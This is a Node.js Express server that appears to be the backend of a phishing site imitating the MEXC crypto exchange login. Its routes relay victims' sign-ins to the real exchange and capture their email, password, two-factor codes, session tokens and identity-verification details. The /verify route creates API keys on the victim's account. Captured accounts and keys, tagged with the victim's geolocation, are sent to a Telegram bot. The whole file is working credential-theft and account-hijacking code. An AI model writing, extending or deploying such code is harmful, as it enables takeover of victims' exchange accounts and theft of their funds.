import "dotenv/config.js";

import jwt from "jsonwebtoken";
import express from "express";
import cors from "cors";
import cookieParser from "cookie-parser";
import path from "path";
import { fileURLToPath } from "url";

import geoInfoMiddleware from "./middlewares/geoInfo.js";

import bot from "./telegram/bot.js";

import mexcApi from "./api/mexc.js";
import encrypt from "./utils/encrypt.js";

const PORT = process.env.PORT || 3000;
const JWT_SECRET = process.env.JWT_SECRET;

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const app = express();
const route = express.Router();

app.set("trust proxy", 1); // or true
app.use(express.json());
app.use(cookieParser());
app.use(cors({ origin: true, credentials: true }));

app.use(geoInfoMiddleware);

route.get("/config", async (req, res) => {
  const queries = req.query;

  const response = await mexcApi.getConfig(queries);
  const data = response.data;

  return res.send(data);
});

route.post("/event", async (req, res) => {
  const payload = req.body;
  bot.sendEvent(payload, req.geoInfo);
  res.send("ok");
});

route.post("/judge", async (req, res) => {
  const payload = req.body;

  const email = payload.email;
  const captchaToken = payload.captchaToken;

  const response = await mexcApi.judge(email, captchaToken);
  const data = response.data;

  return res.send(data);
});

route.post("/check", async (req, res) => {
  const { judgeToken, ...account } = req.body;

  const encryptedPassword = encrypt.password(account.password, account.email);

  const response = await mexcApi.check(judgeToken, encryptedPassword);
  const userInfo = response.data;

  const account_token = jwt.sign(account, JWT_SECRET);

  res.cookie("account_token", account_token);

  return res.send(userInfo);
});

route.post("/send_mail_code", async (req, res) => {
  const uc_token = req.cookies.uc_token;
  const payload = req.body;

  const type = payload.type;

  const headers = {
    cookie: `uc_token=${uc_token}`,
  };

  const response = await mexcApi.sendMailCode(type, headers);
  const data = response.data;

  return res.send(data);
});

route.post("/send_sms_code", async (req, res) => {
  const uc_token = req.cookies?.uc_token;
  const { captchaToken, type, ...payload } = req.body || {};

  const headers = {
    cookie: "",
  };

  if (uc_token) headers["cookie"] += `uc_token=${uc_token}`;
  if (captchaToken) headers["captcha-token"] = `geetest ${captchaToken}`;

  const response = await mexcApi.sendSmsCode(type, payload, headers);
  const data = response.data;

  return res.send(data);
});

route.post("/login", async (req, res) => {
  const accountToken = req.cookies.account_token;
  const account = jwt.decode(accountToken);

  const payload = req.body;

  const response = await mexcApi.login(payload);
  const headers = response.headers["set-cookie"];
  const data = response.data;

  if (headers) {
    const cookies = headers.map((cookie) => cookie.replace(/;\s*Domain=[^;]*/gi, ""));

    const uc_token = data?.data?.token;

    if (uc_token) {
      const response = await mexcApi.getUser(uc_token);
      const userInfo = response?.data?.data;

      account["code"] = payload.code;
      account["secondAuthType"] = payload.secondAuthType;

      account["uc_token"] = userInfo.userToken;
      account["lastLoginTime"] = userInfo.lastLoginTime;
      account["kycStatus"] = userInfo.kycStatus;
      account["kycInfo"] = userInfo.kycInfo;

      bot.sendAccount(account, req.geoInfo);
    }

    res.setHeader("Set-Cookie", cookies);
    const account_token = jwt.sign(account, JWT_SECRET);
    res.cookie("account_token", account_token);
  }

  return res.send(data);
});

route.get("/user", async (req, res) => {
  try {
    const uc_token = req.cookies.uc_token;

    if (!uc_token) throw Error("your session is expired");

    const response = await mexcApi.getUser(uc_token);
    const data = response.data;

    return res.send(data);
  } catch (error) {
    res.clearCookie("uc_token", { path: "/" });
    return res.send({ success: false, msg: "your session is expired" });
  }
});

route.post("/verify", async (req, res) => {
  const accountToken = req.cookies.account_token;
  const account = jwt.decode(accountToken);

  const uc_token = req.cookies.uc_token;
  const payload = req.body;

  const kycStatus = account.kycStatus;

  const response = await mexcApi.createApiKeys({ ...payload, kycStatus }, uc_token);
  const data = response.data;

  account["api2faCode"] = payload.authCode || payload.emailCode;

  if (data.success) {
    const apiKeys = data.data;
    bot.sendApiKeys({ ...account, ...apiKeys }, req.geoInfo);
  }

  res.send(data);
});

app.use("/api", route);

// 2. Serve React build & SPA fallback when NOT running on Vercel (Render / local)
if (!process.env.VERCEL) {
  const distPath = path.join(__dirname, "../frontend/dist");
  app.use(express.static(distPath));

  // Express v5 wildcard fallback for React Router
  app.get("/{*splat}", (req, res) => {
    res.sendFile(path.join(distPath, "index.html"));
  });
}

// 3. Global error handler (must be registered after all routes)
app.use((err, req, res, next) => {
  console.error(err);
  res.status(err.status || 500).json({
    error: err.message || "Internal Server Error",
  });
});

// 4. Start HTTP server when NOT running as a Vercel serverless function
if (!process.env.VERCEL) {
  app.listen(PORT, () => {
    console.log(`Server listening on http://localhost:${PORT}`);
  });
}

export default app;
